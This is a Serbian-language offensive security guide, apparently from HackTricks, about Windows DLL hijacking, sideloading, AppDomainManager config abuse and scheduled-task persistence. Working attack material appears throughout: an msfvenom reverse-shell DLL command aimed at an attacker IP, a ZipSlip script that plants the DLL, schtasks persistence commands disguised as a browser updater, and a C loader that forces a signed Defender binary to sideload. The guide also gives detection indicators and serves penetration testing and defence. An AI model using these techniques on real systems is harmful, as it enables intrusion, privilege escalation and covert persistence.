# <span class="translation-source-anchor" id="dll-hijacking"></span>Otmica DLL-a

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Osnovne informacije

Otmica DLL-a podrazumeva manipulisanje pouzdanom aplikacijom kako bi učitala zlonamerni DLL. Ovaj izraz obuhvata više taktika, kao što su **lažiranje DLL-a, DLL injekcija i DLL side-loading**. Koristi se prvenstveno za izvršavanje koda i uspostavljanje postojanosti, a ređe za eskalaciju privilegija. Iako je ovde naglasak na eskalaciji, način otmice ostaje isti bez obzira na cilj.

### <span class="translation-source-anchor" id="common-techniques"></span>Uobičajene tehnike

Za otmicu DLL-a koristi se nekoliko metoda, a delotvornost svake zavisi od načina na koji aplikacija učitava DLL-ove:<sup>[[4]](#references)</sup>

1. **Zamena DLL-a**: Zamena izvornog DLL-a zlonamernim, uz mogućnost korišćenja DLL proxying tehnike radi očuvanja funkcionalnosti izvornog DLL-a.
2. **Otmica redosleda pretrage DLL-ova**: Postavljanje zlonamernog DLL-a na putanju koja se pretražuje pre putanje do legitimnog DLL-a, čime se iskorišćava način na koji aplikacija pretražuje putanje.
3. **Otmica fantomskog DLL-a**: Pravljenje zlonamernog DLL-a koji će aplikacija učitati misleći da je to potreban DLL koji ne postoji.
4. **Preusmeravanje DLL-a**: Menjanje parametara pretrage, kao što su `%PATH%` ili datoteke `.exe.manifest` / `.exe.local`, kako bi se aplikacija usmerila na zlonamerni DLL.
5. **Zamena WinSxS DLL-a**: Zamena legitimnog DLL-a zlonamernim u direktorijumu WinSxS, što je metoda često povezana sa DLL side-loading tehnikom.
6. **Otmica DLL-a putem relativne putanje**: Postavljanje zlonamernog DLL-a u direktorijum pod kontrolom korisnika zajedno sa kopiranom aplikacijom, po uzoru na tehnike Binary Proxy Execution.

Aplikacija takođe može da ima **sopstveni učitavač DLL-ova**. Proces sa povišenim privilegijama može da pregleda poddirektorijum kao što je `Libraries` ili `Plugins` i prosledi izabrani DLL pomoćnom programu, nezavisno od uobičajenog Windows redosleda pretrage DLL-ova. Ako drugi nalog može da pravi datoteke upravo u tom direktorijumu, smatrajte to osnovom za dalju proveru: potvrdite identitet procesa, efektivne ACL dozvole direktorijuma, pravilo izbora datoteke i dostupnu operaciju učitavanja. To što je u direktorijum pored izvršne datoteke moguće upisivati ne dokazuje da proces iz njega učitava DLL-ove.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>Naknadno dodavanje PE uvoza posle instalacije

Kod klasičnog side-loading pristupa pouzdana PE datoteka ostaje neizmenjena, a napad se oslanja na razrešavanje imena DLL-a. **Dodavanje uvoza** umesto toga menja PE datoteku koju pouzdani program već učitava. Napadač dodaje deskriptor uvoza i povezane stavke za pretragu i IAT za DLL pod svojom kontrolom. Kada Windows rekurzivno razreši tu zavisnost, mapira dodati DLL i pokreće njegov inicijalizacioni kod unutar inače legitimnog procesa. Ovo je izmena PE datoteke na disku, a ne ista operacija kao zamena pokazivača na funkciju u aktivnoj IAT tabeli pomoću runtime hook-a.<sup>[[31]](#references)[[32]](#references)</sup>

Izmenjena PE datoteka može biti posrednička DLL datoteka dobavljača, a ne izvršna datoteka koju pokreće korisnik ili Task Scheduler. Lanac koji se može ponovo koristiti izgleda ovako:<sup>[[32]](#references)</sup>

1. Kopirajte legitimnu izvršnu datoteku i njene zavisnosti u direktorijum pod kontrolom napadača.
2. Izmenite strukture uvoza jedne zavisnosti tako da upućuju na zlonamerni DLL, uz očuvanje očekivanih izvezenih funkcija te zavisnosti i njenog normalnog ponašanja.
3. Podesite automatsko pokretanje ili zakazani zadatak tako da pokrene legitimnu izvršnu datoteku. Učitavač mapira izmenjenu zavisnost, a zatim i novouvezeni DLL. Pogledajte [Eskalacija privilegija pomoću automatskog pokretanja](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks) za nabrajanje zadataka.
4. Zahtevne operacije držite van `DllMain`; posmatrani učitavač je napravio radnu nit i u njoj nastavio dešifrovanje sprovođeno u fazama.

Ovo se razlikuje od kompromitovanja dobavljačevog lanca snabdevanja ako je dobavljačev paket čist, a izmena uvoza nastane nakon instalacije. Proverite svaki modul u direktorijumu sa pripremljenim datotekama, ne samo izvršnu datoteku domaćina: uporedite spiskove uvezenih zavisnosti i heš vrednosti sa poznatom ispravnom instalacijom, proverite potpise i istražite binarne datoteke dobavljača pokrenute sa neočekivanih lokacija na koje je moguće upisivati, kao što je `C:\ProgramData`. Zakazani zadatak koji upućuje na kopirani program za prijavljivanje padova ili ažuriranje u takvom direktorijumu posebno je korisno polazište za dalju istragu.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>Otmica AppDomainManager-a (`<exe>.config` + napadačeva assembly datoteka)

Klasični DLL sideloading nije jedini način da se pouzdan **.NET Framework** proces navede da učita napadačev kod. Ako je ciljna izvršna datoteka **managed** aplikacija, CLR proverava i **konfiguracionu datoteku aplikacije** nazvanu po izvršnoj datoteci (na primer `Setup.exe.config`). Ta datoteka može da definiše prilagođeni **AppDomainManager**. Ako konfiguracija upućuje na assembly datoteku pod kontrolom napadača, postavljenu pored EXE datoteke, CLR je učitava **pre uobičajenog toka izvršavanja koda aplikacije**, a ona se izvršava unutar pouzdanog procesa.<sup>[[24]](#references)</sup>

Prema Microsoft-ovoj šemi konfiguracije za .NET Framework, i `<appDomainManagerAssembly>` i `<appDomainManagerType>` moraju biti prisutni da bi se koristio prilagođeni upravljač.<sup>[[16]](#references)[[17]](#references)</sup>

Minimalna konfiguracija:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Minimalni menadžer:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Praktične napomene:
- Ova tehnika je **specifična za .NET Framework**. Oslanja se na način na koji CLR obrađuje konfiguraciju, a ne na redosled pretrage Win32 DLL-ova.
- Program koji je pokreće zaista mora biti **upravljiva EXE datoteka**. Za brzu proveru koristite `sigcheck -m target.exe`, `corflags target.exe` ili proverite da li u PE metapodacima postoji **CLR Runtime Header**.
- Naziv konfiguracione datoteke mora se tačno podudarati s nazivom izvršne datoteke (`<binary>.config`) i ona se obično nalazi **pored EXE datoteke**.
- Ovo je korisno kod **potpisanih Microsoftovih datoteka ili datoteka drugih proizvođača** jer pouzdana EXE datoteka ostaje netaknuta, dok se zlonamerni upravljivi sklop izvršava unutar njenog procesa.
- Ako već imate direktorijum instalacionog programa ili ažuriranja u koji možete da upisujete, preotimanje AppDomainManager-a može se koristiti kao **prva faza**, a zatim, u kasnijim fazama, mogu uslediti klasično učitavanje DLL-a uz legitimnu aplikaciju ili reflektivno učitavanje.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Potpisani tip AppDomainManager-a kao sredstvo za iskorišćavanje konfiguracione datoteke

Uobičajeno preotimanje konfiguracije AppDomainManager-a opisano iznad upućuje na sklop koji je pripremio napadač. Drugačiji put u .NET Framework-u koristi **potpisani sklop**, postavljen uz program koji ga pokreće ili dostupan na drugi način, čiji tip menadžera čita prateće podatke pod kontrolom napadača. Napadaču je i dalje potrebna kontrola nad datotekom `.exe.config` koja se nalazi pored upravljivog programa i nad sekundarnim datotekama; potpis izabranog sklopa ne čini bezbednim konfiguracione podatke koje taj sklop prima. Konfiguracioni mehanizam je ustaljeno ponašanje AppDomainManager-a, dok je ulančavanje preko potpisanog tipa opisano u nastavku uočeno u analizi NetamLoader-a.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

U tom lancu konfiguracija bira `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` iz `Microsoft.HostIntegration.Connectors`. Pri inicijalizaciji se u direktorijumu aplikacije traži `fabric.config`. Stavka `customType` navodi `System.Resources.ResXResourceSet` i prosleđuje `Resources.resx` kao argument njegovog konstruktora, čime se dolazi do parsera resursa bez isporučivanja DLL-a menadžera koji je napravio napadač. Za ovo je neophodno da potpisani sklop povezan sa AppFabric-om i navedene klase framework-a budu dostupni na ciljnom sistemu; ovo nije univerzalna osobina svake upravljive EXE datoteke.<sup>[[35]](#references)</sup> Konfigurisani AppDomainManager takođe zahteva aplikaciju s punim poverenjem; u suprotnom CLR izaziva izuzetak `TypeLoadException`.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

Sadržaj `Resources.resx` je mesto na kojem se obavlja deserijalizacija, a ne samo datoteka sa podacima; pogledajte [RESX u BinaryFormatter i XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). U opisanoj fazi, XAML učitavač je takođe izvodio svoj AES ključ iz SHA-256 heša **kompletne komandne linije procesa domaćina pretvorene u mala slova** i koristio prvih 16 bajtova dekodiranog bloba kao IV. Ponovno pokretanje sa istim datotekama, ali drugačijom komandnom linijom, zato dovodi do neuspešne dekripcije pre učitavanja sledećeg XAML-a.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager kao alat za preuzimanje + početna komponenta za zakazani zadatak

Praktičan obrazac napada jeste da se pouzdani upravljani EXE upari i sa zlonamernom datotekom `*.config` i sa zlonamernom AppDomainManager DLL bibliotekom koja služi samo kao **mala početna komponenta**:<sup>[[25]](#references)</sup>

1. Korisnik pokreće potpisani .NET instalacioni program ili alat za ažuriranje sa uverljive lokacije kao što je `%USERPROFILE%\Downloads`.
2. Konfiguraciona datoteka koja se nalazi uz njega navodi CLR da učita napadačev sklop **pre nego što** se pokrene logika legitimne aplikacije.
3. Zlonamerni menadžer sprovodi **proveru putanje** (na primer, nastavlja samo ako se EXE domaćina pokreće iz `Downloads`, a drugoj fazi dozvoljava pokretanje samo iz `%LOCALAPPDATA%`).
4. Ako provera uspe, preuzima stvarni payload na putanju na koju korisnik može da upisuje, kao što je `%LOCALAPPDATA%\PerfWatson2.exe`, i uspostavlja trajnost pomoću zakazanog zadatka.

Zašto je ova varijanta važna:
- Potpisani EXE domaćina ostaje neizmenjen, pa se kompromitacija može prevideti pri trijaži koja proverava samo heš glavne binarne datoteke.
- Jednostavna **anti-analiza zasnovana na putanji** je česta: premeštanje trojke ZIP/EXE/DLL na Desktop, u Temp ili na putanju sandbox okruženja može namerno da prekine lanac.
- AppDomainManager DLL prve faze može ostati mala i neupadljiva, dok se stvarni implant preuzima kasnije.

Minimalan primer uspostavljanja trajnosti koji se često viđa uz ovaj obrazac:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Napomene:
- ` /rl highest` znači **najviši dostupan** za tog korisnika/sesiju; samo po sebi ne garantuje eskalaciju na SYSTEM.
- Ovu tehniku je često prikladnije svrstati u **izvršavanje/održavanje pristupa zloupotrebom .NET konfiguracije** nego u klasično DLL hijacking iskorišćavanjem redosleda pretrage za nedostajućim DLL-om, iako operateri često povezuju oba postupka.

Pokazatelji za otkrivanje:
- Potpisane .NET izvršne datoteke pokrenute iz **putanja za raspakivanje ZIP arhiva**, `Downloads`, `%TEMP%` ili drugih fascikli u koje korisnik može da upisuje, uz **datoteku smeštenu uz njih** `<exe>.config`.
- Novi zakazani zadaci čija radnja upućuje na `%LOCALAPPDATA%`, `%APPDATA%` ili `Downloads` i čija imena oponašaju programe za ažuriranje pregledača ili dobavljača softvera.
- Kratkotrajni upravljani bootstrap procesi koji odmah preuzimaju drugu EXE datoteku, a zatim pokreću `schtasks.exe`.
- Uzorci koji se rano završavaju ako se putanja izvršne datoteke ne poklapa sa očekivanim direktorijumom u korisničkom profilu.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Preuzimanje postojećeg zakazanog zadatka radi ponovnog pokretanja lanca učitavanja sa strane

Kada tražite načine održavanja pristupa, nemojte tražiti samo **pravljenje novog zadatka**. Neke napadačke grupe čekaju da legitiman instalacioni program napravi **uobičajeni zadatak za ažuriranje**, a zatim **prepišu radnju zadatka** tako da njegovo postojeće ime, autor i okidač braniocima ostanu poznati.

Postupak koji se može ponavljati:
1. Instalirajte/pokrenite legitiman softver i pronađite zadatak koji on inače pravi.
2. Izvezite XML zadatka i zabeležite trenutne vrednosti `<Exec><Command>` / `<Arguments>`.<sup>[[23]](#references)</sup>
3. Zamenite samo radnju tako da zadatak pokreće vašu **pouzdanu host EXE datoteku** iz pripremnog direktorijuma u koji korisnik može da upisuje, a ona zatim učitava stvarni payload sa strane ili preko AppDomain-a.
4. Ponovo registrujte zadatak pod istim imenom umesto da pravite nov, upadljiv artefakt za održavanje pristupa.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Zašto je prikrivenije:
- Naziv zadatka i dalje može da izgleda legitimno (na primer, kao alat dobavljača za ažuriranje).
- Pokreće ga **Task Scheduler servis**, pa provera roditeljskih procesa i procesa predaka često vidi očekivani lanac zakazivanja umesto `explorer.exe`.
- DFIR timovi koji traže samo **nove nazive zadataka** mogu da propuste zadatak čija je registracija već postojala, ali čija akcija sada upućuje na `%LOCALAPPDATA%`, `%APPDATA%` ili drugu putanju pod kontrolom napadača.

Brze polazne tačke za pretragu:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- Uporedite `C:\Windows\System32\Tasks\*` XML i `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` metapodatke s referentnim stanjem.
- Postavite upozorenje kada se **zadatak za ažuriranje koji izgleda kao da potiče od dobavljača** izvršava iz **direktorijuma u koje korisnik može da piše** ili pokreće .NET EXE uz koji se nalazi datoteka `*.config`.

> [!TIP]
> Za postupak korak po korak koji nadograđuje DLL sideloading HTML međufazom, AES-CTR konfiguracijama i .NET implantima, pogledajte tok rada u nastavku.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Vezivanje sideloaded faze za komandnu liniju servisa

Sideloaded DLL može da zahteva više od očekivanog host EXE-a i naziva DLL-a. Mandiant je opisao loader koji vezuje dešifrovanje payload-a za argument komandne linije i naziv host izvršne datoteke.<sup>[[33]](#references)</sup> U kasnijem lancu zasnovanom na servisu, kopirani legitimni host učitao je susedni `mscoree.dll`, koji je eksportovao `LockClrVersion` i dešifrovao svoju ugrađenu fazu tek nakon što je iz argumenta servisa i osnovnog naziva host izvršne datoteke izveo AES-128 ključ. Svaki ulaz je skraćen ili dopunjen NUL bajtovima do 16 bajtova; ključ dobijen operacijom nad pojedinačnim bajtovima bio je `argument XOR embedded_key XOR executable_basename`, a zatim je payload dešifrovan pomoću AES-CBC-a bez dopunjavanja. Preimenovanje hosta ili njegovo pokretanje bez očekivanog argumenta menja ključ i sprečava dešifrovanje ove faze, čak i ako se DLL i dalje učita. Pri reprodukovanju ili analizi ove varijante sačuvajte tačan argument komandne linije i osnovni naziv datoteke.<sup>[[34]](#references)</sup>

Ovo je **uslov za aktiviranje payload-a nadograđen na uobičajeni DLL sideloading**, a ne novo pravilo redosleda pretrage DLL-ova niti samo po sebi mehanizam za eskalaciju privilegija. Bezbednosni kontekst servisa određuje nivo privilegija koji se dobija. [Tok rada za C2 preko GitHub issue/file mehanizma](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) zasebno dokumentuje kasniji transport.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Pronalaženje DLL-ova koji nedostaju

Najčešći način da se pronađu DLL-ovi koji nedostaju u sistemu jeste pokretanje [procmon-a](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) iz Sysinternals-a, uz **podešavanje** **sledeća 2 filtera**:

![Uobičajene tehnike - Pronalaženje DLL-ova koji nedostaju: Najčešći način da se pronađu DLL-ovi koji nedostaju u sistemu jeste pokretanje procmon-a iz Sysinternals-a, uz podešavanje sledeća 2 filtera](<../../../images/image (961).png>)

![Uobičajene tehnike - Pronalaženje DLL-ova koji nedostaju: Najčešći način da se pronađu DLL-ovi koji nedostaju u sistemu jeste pokretanje procmon-a iz Sysinternals-a, uz podešavanje sledeća 2 filtera](<../../../images/image (230).png>)

i prikazivanje samo **aktivnosti sistema datoteka**:

![Uobičajene tehnike - Pronalaženje DLL-ova koji nedostaju: i prikazivanje samo aktivnosti sistema datoteka](<../../../images/image (153).png>)

Ako tražite **DLL-ove koji nedostaju uopšte**, **ostavite** ovo da radi **nekoliko sekundi**.\
Ako tražite **DLL koji nedostaje u određenoj izvršnoj datoteci**, podesite još jedan filter, na primer **"Process Name" "contains" `<exec name>`**, pokrenite tu datoteku i zaustavite beleženje događaja.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Iskorišćavanje DLL-ova koji nedostaju

Da biste eskalirali privilegije, potražite **DLL koji privilegovani proces pokušava da učita** s lokacije u koju možete da pišete. To može da se dogodi kada kontrolišete direktorijum koji se pretražuje pre direktorijuma s legitimnim DLL-om ili kada traženi DLL ne postoji, a možete da pišete u jedan od direktorijuma koji se pretražuju.

### <span class="translation-source-anchor" id="dll-search-order"></span>Redosled pretrage DLL-ova

**U** [**Microsoft dokumentaciji**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **možete da pronađete kako se DLL-ovi konkretno učitavaju.**

**Windows aplikacije** traže DLL-ove prema skupu **unapred definisanih putanja pretrage**, određenim redosledom. Do problema DLL hijacking-a dolazi kada se zlonamerni DLL ciljano postavi u jedan od tih direktorijuma, tako da se učita pre autentičnog DLL-a. Jedan način da se to spreči jeste da se obezbedi da aplikacija koristi apsolutne putanje kada upućuje na DLL-ove koji su joj potrebni.

U nastavku možete videti **redosled pretrage DLL-ova na 32-bitnim** sistemima:

1. Direktorijum iz kog je aplikacija učitana.
2. Sistemski direktorijum. Koristite funkciju [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya) da biste dobili putanju ovog direktorijuma.(_C:\Windows\System32_)
3. 16-bitni sistemski direktorijum. Ne postoji funkcija koja pribavlja putanju ovog direktorijuma, ali se on pretražuje. (_C:\Windows\System_)
4. Windows direktorijum. Koristite funkciju [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya) da biste dobili putanju ovog direktorijuma.
   1. (_C:\Windows_)
5. Trenutni direktorijum.
6. Direktorijumi navedeni u promenljivoj okruženja PATH. Imajte u vidu da to ne uključuje putanju za pojedinačnu aplikaciju navedenu ključem registra **App Paths**. Ključ **App Paths** se ne koristi pri određivanju putanje pretrage DLL-ova.

To je **podrazumevani** redosled pretrage kada je **SafeDllSearchMode** omogućen. Kada je onemogućen, trenutni direktorijum prelazi na drugo mesto. Da biste onemogućili ovu funkciju, kreirajte vrednost registra **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** i postavite je na 0 (podrazumevano je omogućena).

Ako se funkcija [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) pozove sa **LOAD_WITH_ALTERED_SEARCH_PATH**, pretraga počinje u direktorijumu izvršnog modula koji **LoadLibraryEx** učitava.

Na kraju, DLL može da se učita pomoću apsolutne putanje, a ne po nazivu. U tom slučaju Windows traži sam DLL samo na toj putanji; zavisnosti koje se traže po nazivu i dalje prate odgovarajući redosled pretrage.

Postoje i drugi načini da se izmeni redosled pretrage, ali ih ovde neću objašnjavati.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Povezivanje proizvoljnog upisa u datoteku sa hijacking-om DLL-a koji nedostaje

**Povezana tehnika:** [promena tačke montiranja uslovljena oplock-om protiv privilegovane sanacije](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Koristite **ProcMon** filtere (`Process Name` = ciljni EXE, `Path` završava se sa `.dll`, `Result` = `NAME NOT FOUND`) da prikupite nazive DLL-ova koje proces pokušava da pronađe, ali ne uspeva.<sup>[[14]](#references)</sup>
2. Ako se binarna datoteka pokreće po **rasporedu/kao servis**, DLL s jednim od tih naziva, postavljen u **direktorijum aplikacije** (stavka #1 u redosledu pretrage), biće učitan pri sledećem izvršavanju. U jednom slučaju .NET skenera proces je tražio `hostfxr.dll` u `C:\samples\app\` pre nego što je učitao stvarnu kopiju iz `C:\Program Files\dotnet\fxr\...`.
3. Napravite payload DLL (npr. reverse shell) s bilo kojim eksportom: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. Ako je mogućnost koju imate **proizvoljan upis u stilu ZipSlip-a**, napravite ZIP čija stavka izlazi iz direktorijuma za raspakivanje, tako da DLL završi u direktorijumu aplikacije:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Dostavite arhivu u nadgledano prijemno sanduče ili deljeni direktorijum; kada zakazani zadatak ponovo pokrene proces, on učitava zlonamerni DLL i izvršava vaš kod pod nalogom servisa.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Smeštanje u direktorijum za DLL side-load određeno konfiguracijom

Daljinski preuzeta **konfiguracija resursa**, a ne samo manifest za ažuriranje izvršne datoteke, može da odredi gde klijent čuva preuzete datoteke. U pogođenim izdanjima programa Sogou Input Method za Windows pre verzije 16.10, `SGTool.exe --appid=scdreg -update` preuzeta je konfiguracija ikone za brendirani rečnik putem HTTP-a. Odgovor je koristio AES-256-CBC sa ključem i IV-om ugrađenim u `SGTool.exe`, pa šifrovanje nije potvrđivalo identitet servera. Napadač koji kontroliše DNS razrešavanje ili HTTP odgovor mogao bi da podmetne zamensku šifrovanu konfiguraciju. Njeni URL-ovi za preuzimanje, koji se poklapaju `md5` vrednosti, i `icon` Polja odredišta mogla su se menjati zajedno; kontrolna suma je potvrđivala datoteke koje je izabrao napadač, a ne njihovo poreklo od dobavljača.<sup>[[36]](#references)</sup>

Pratite **konfiguraciono polje → sačuvana datoteka → okidač izvršavanja**. U ovom slučaju, falsifikovani unosi za ikone sačuvali su potpisanu izvršnu datoteku kao `\SogouInput\Components\SogouComMgr.exe` i DLL kao `\SogouInput\Components\libcef.dll`. Kasnija instalacija ili učitavanje komponente pokrenuli su podmetnuti menadžer, koji je učitao DLL smešten pored njega. Alternativno, legitimni menadžer mogao je da pokrene pripremljenu pomoćnu izvršnu datoteku iz verzionisanog `\Components\biz_center\<version_number>\` direktorijum prilikom obrade `-invoke BizCenterComBundle BizCenterCom`; pomoćni program je zatim učitao susedni DLL putem side-loadinga. Ova dva pristupa ne mogu se koristiti istovremeno: prvi zamenjuje upravljač koji je potreban drugom. Oba mogu da poremete rad aplikacije, a nova verzija komponente može da zaobiđe pripremljeni direktorijum za određenu verziju. Izvršavanje se odvija u kontekstu komponente, ne nužno s povišenim privilegijama. Za povezanu granicu neautentifikovanih metapodataka i kontrolne sume pogledajte [otmicu automatskog ažuriranja](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system).<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>Prinudno učitavanje DLL-a iz napadačeve fascikle pomoću RTL_USER_PROCESS_PARAMETERS.DllPath

Napredan način da se predvidljivo utiče na putanju pretrage DLL-ova novokreiranog procesa jeste postavljanje polja DllPath u RTL_USER_PROCESS_PARAMETERS pri kreiranju procesa pomoću nativnih API-ja biblioteke ntdll. Ako se tu navede direktorijum pod kontrolom napadača, ciljni proces koji učitava uvezeni DLL po imenu (bez apsolutne putanje i bez korišćenja opcija za bezbedno učitavanje) može se primorati da učita zlonamerni DLL iz tog direktorijuma.

Osnovna ideja
- Napravite parametre procesa pomoću RtlCreateProcessParametersEx i navedite prilagođenu vrednost DllPath koja pokazuje na fasciklu pod vašom kontrolom (npr. direktorijum u kojem se nalazi vaš dropper/unpacker).
- Kreirajte proces pomoću RtlCreateUserProcess. Kada ciljni izvršni fajl učitava DLL po imenu, učitavač će tokom pronalaženja DLL-a proveriti navedeni DllPath, što omogućava pouzdano učitavanje DLL-a iz napadačeve fascikle čak i kada se zlonamerni DLL ne nalazi u istom direktorijumu kao ciljni EXE.

Napomene/ograničenja
- Ovo utiče na podređeni proces koji se kreira; razlikuje se od SetDllDirectory, koji utiče samo na trenutni proces.
- Ciljni proces mora da uvozi DLL ili da ga učitava pomoću LoadLibrary po imenu (bez apsolutne putanje i bez korišćenja LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories).
- KnownDLLs i hardkodovane apsolutne putanje ne mogu se preoteti. Prosleđeni izvozi i SxS mogu promeniti redosled prioriteta.

Minimalni primer u jeziku C (ntdll, široki stringovi, pojednostavljeno rukovanje greškama):

<details>
<summary>Kompletan primer u jeziku C: prinudno učitavanje DLL-a iz napadačeve fascikle pomoću RTL_USER_PROCESS_PARAMETERS.DllPath</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Primer operativne upotrebe
- Postavite zlonamerni xmllite.dll (koji izvozi potrebne funkcije ili prosleđuje pozive pravom DLL-u) u svoj direktorijum DllPath.
